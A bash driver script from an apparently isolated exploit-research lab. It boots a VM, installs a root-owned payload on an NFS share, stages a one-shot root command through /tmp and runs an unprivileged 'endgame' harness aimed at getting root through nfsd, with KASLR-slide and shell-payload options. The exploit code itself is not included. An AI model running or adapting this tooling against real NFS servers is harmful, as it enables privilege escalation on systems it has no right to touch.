#!/usr/bin/env bash
# TF-2 driver for inst-1 ONLY.  Never touches inst-2/3/4 and never runs
# `multi.sh down`.  It starts inst-1 if the host reconciler killed it (the only
# unavoidable `up`, with no argument other than 1), forces a single online CPU
# (VM_CPUS=1 semantics), installs the payload, runs one end-game boot and pulls
# every artefact back to the HOST immediately (the reconciler can kill the
# qemu at any moment).
#
# The ATTACK path is unprivileged: the harness runs as `lab` (uid 1000), no
# sudo.  sudo is used only for lab scaffolding (container up, installing the
# root-owned payload script, cleaning proofs, reading dmesg).  TF_KC=1 is the
# one exception: kcore/kallsyms instrumentation needs root.
#
# usage: experiments/tf2_drive.sh <boot-id> [endgame|march] [VAR=val ...]
#   examples:
#     experiments/tf2_drive.sh i60 endgame
#     experiments/tf2_drive.sh i61 endgame TF_PAYLOAD=shell TF_SHELL_TIMEOUT=20
#     experiments/tf2_drive.sh i62 endgame TF_KC=1 TF_SLIDE_FORCE=0x3ac00000
set -uo pipefail
cd "$(dirname "$0")/.."
BOOT=${1:?boot id}
MODE=${2:-endgame}
shift 2 || true
KEY=lab/vm/id_lab
SSH="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR"
G=/home/lab/nfs2root/experiments
INST=${TF_INST:-1}
SPORT=$((2222 + INST))

running() { ssh $SSH -o ConnectTimeout=6 -i $KEY -p $SPORT lab@127.0.0.1 true 2>/dev/null; }

# Restore BEFORE the liveness check: after a trigger the guest is wedged (sshd
# unreachable) and loadvm is exactly what brings it back.
if [ "${TF_RESTORE:-0}" = 1 ]; then
  echo "[drive] inst-$INST: loadvm ${TF_SNAP:-base}"
  ./experiments/tf2_vmctl.sh restore "${TF_SNAP:-base}" "$INST" >/tmp/tf2_load_$BOOT.log 2>&1 \
    || { tail -3 /tmp/tf2_load_$BOOT.log; exit 1; }
  sleep 3
fi

if ! running; then
  if [ "${TF_ALLOW_UP:-0}" = 1 ]; then
    echo "[drive] inst-$INST down: booting up to instance $INST (TF_ALLOW_UP=1)"
    VM_CPUS=1 ./lab/multi.sh up "$INST" >/tmp/tf2_up_$BOOT.log 2>&1 || {
        tail -5 /tmp/tf2_up_$BOOT.log; exit 1; }
  else
    echo "[drive] inst-$INST is DOWN and TF_ALLOW_UP!=1 (agents must not boot" \
         "VMs; ask the orchestrator)." >&2
    exit 3
  fi
fi

if [ "${TF_RESET:-0}" = 1 ]; then
  echo "[drive] hard reset (fresh kernel heap: an oopsed nfsd holds locks and
  the next run hangs)"
  ./lab/multi.sh reset "$INST" >/tmp/tf2_reset_$BOOT.log 2>&1 || tail -3 /tmp/tf2_reset_$BOOT.log
fi

# ---- lab scaffolding (the only root steps besides dmesg) -------------------
ssh $SSH -i $KEY -p $SPORT lab@127.0.0.1 \
  'sudo -n /root/nfs2root-lab/guest-setup.sh container-up >/dev/null 2>&1 ||
   sudo -n lxc-start -n nfsd 2>/dev/null; sleep 2;
   sudo -n lxc-attach -n nfsd -- sh -c "echo 300 > /proc/fs/nfsd/nfsv4leasetime" 2>/dev/null;
   for c in 1 2 3; do sudo -n sh -c "echo 0 > /sys/devices/system/cpu/cpu$c/online" 2>/dev/null; done; nproc'

# ---- harness modules: every import must be shipped on every run -----------
HARNESS=${TF_HARNESS:-tf2_endgame2.py}
# TF_HARNESS may be a repo-relative path (nfs2root.py is shipped as-is; the
# unified entrypoint finds tf2_endgame2.py next to it in the guest).
case "$HARNESS" in
  */*) HARNESS_SRC=$HARNESS; HARNESS_NAME=$(basename "$HARNESS") ;;
  *)   HARNESS_SRC=experiments/$HARNESS; HARNESS_NAME=$HARNESS ;;
esac
[ -f "$HARNESS_SRC" ] || { echo "[drive] missing $HARNESS_SRC"; exit 1; }
scp $SSH -i $KEY -P $SPORT "$HARNESS_SRC" lab@127.0.0.1:$G/$HARNESS_NAME >/dev/null || exit 1
for f in tf2_slide.py slide2.py tf2_probe.py ${TF_EXTRA:-}; do
  [ -f experiments/$f ] || { echo "[drive] missing experiments/$f"; exit 1; }
  scp $SSH -i $KEY -P $SPORT experiments/$f lab@127.0.0.1:$G/ >/dev/null || exit 1
done
# watch_agent.py (pulled in by zf_exploit5) imports the archived nfs2root_final
ssh $SSH -i $KEY -p $SPORT lab@127.0.0.1 "mkdir -p $G/legacy" >/dev/null 2>&1 || true
scp $SSH -i $KEY -P $SPORT experiments/legacy/*.py lab@127.0.0.1:$G/legacy/ >/dev/null || exit 1
scp $SSH -i $KEY -P $SPORT experiments/tf2_payload.sh lab@127.0.0.1:/tmp/tf2_payload.sh >/dev/null || exit 1

ssh $SSH -i $KEY -p $SPORT lab@127.0.0.1 \
  'sudo -n install -m 755 -o root -g root /tmp/tf2_payload.sh /srv/nfs/shared/x;
   sudo -n rm -f /srv/nfs/shared/p /srv/nfs/shared/out /tmp/p /tmp/tf_shell /tmp/tf_cmd;
   sudo -n dmesg -c >/dev/null'
# the unprivileged attacker configures the payload through world-readable /tmp
CMD_SH="${TF_CMD_SH:-}"
ENVARGS=()
for kv in "$@"; do
  case "$kv" in
    TF_CMD_SH=*) CMD_SH="${kv#TF_CMD_SH=}"; continue ;;  # shipped via stdin
  esac
  ENVARGS+=("$kv")
done
if [ -n "$CMD_SH" ]; then
  echo "[drive] one-shot root command -> /tmp/tf_cmd"
  printf '%s\n' "$CMD_SH" | ssh $SSH -i $KEY -p $SPORT lab@127.0.0.1 \
    'cat > /tmp/tf_cmd; chmod 644 /tmp/tf_cmd'
fi

QENV=""
if [ "${#ENVARGS[@]}" -gt 0 ]; then
  QENV=$(printf '%q ' "${ENVARGS[@]}")
fi
echo "[drive] boot=$BOOT mode=$MODE env:$QENV"
RUN="env $QENV BOOT_ID=$BOOT python3 ./$HARNESS_NAME 10.0.3.50 2049 $MODE"
case " $QENV " in
  *" TF_KC=1 "*|*" TF_KC=yes "*|*" TF_KC=true "*)
     RUN="sudo -n $RUN"; echo "[drive] TF_KC=1 -> instrumented run (root, kcore)" ;;
esac
# The box can wedge a few seconds after the trigger (post-trigger oops), which
# also kills sshd: stream the harness output to the host so the [J] records
# survive even when scp no longer can.  A second short ssh session then grabs
# the proof/dmesg if the guest is still alive.
set -o pipefail
ssh -o ConnectTimeout=10 $SSH -i $KEY -p $SPORT lab@127.0.0.1 \
  "cd $G && $RUN; echo rc=\$?" 2>&1 | tee experiments/tf2_$BOOT.log
echo "[drive] harness stream rc=${PIPESTATUS[0]}"
timeout 30 ssh -o ConnectTimeout=6 $SSH -i $KEY -p $SPORT lab@127.0.0.1 \
  'sudo -n cat /srv/nfs/shared/p 2>/dev/null | head -8;
   echo ---OUT---
   sudo -n cat /srv/nfs/shared/out 2>/dev/null | head -20;
   sudo -n dmesg | tail -40 > /tmp/tf2_dmesg_'"$BOOT"'.txt' 2>/dev/null

# pull whatever is still reachable -- only if the guest answers, otherwise the
# scp would hang on a wedged sshd (the streamed log is the artefact anyway)
if timeout 8 ssh $SSH -o ConnectTimeout=4 -i $KEY -p $SPORT lab@127.0.0.1 true 2>/dev/null; then
  for f in tf2_$BOOT.log tf2_$BOOT.jsonl; do
    timeout 20 scp $SSH -o ConnectTimeout=4 -i $KEY -P $SPORT lab@127.0.0.1:$G/$f experiments/ 2>/dev/null
  done
  timeout 20 scp $SSH -o ConnectTimeout=4 -i $KEY -P $SPORT lab@127.0.0.1:/tmp/tf2_dmesg_$BOOT.txt experiments/ 2>/dev/null
else
  echo "[drive] guest wedged after the trigger: log kept from the stream"
fi
ls -l experiments/tf2_$BOOT.log experiments/tf2_$BOOT.jsonl 2>/dev/null
grep -a -m2 -E '\[ROOT\]|\[SH\]' experiments/tf2_$BOOT.log 2>/dev/null
tail -4 experiments/tf2_dmesg_$BOOT.txt 2>/dev/null
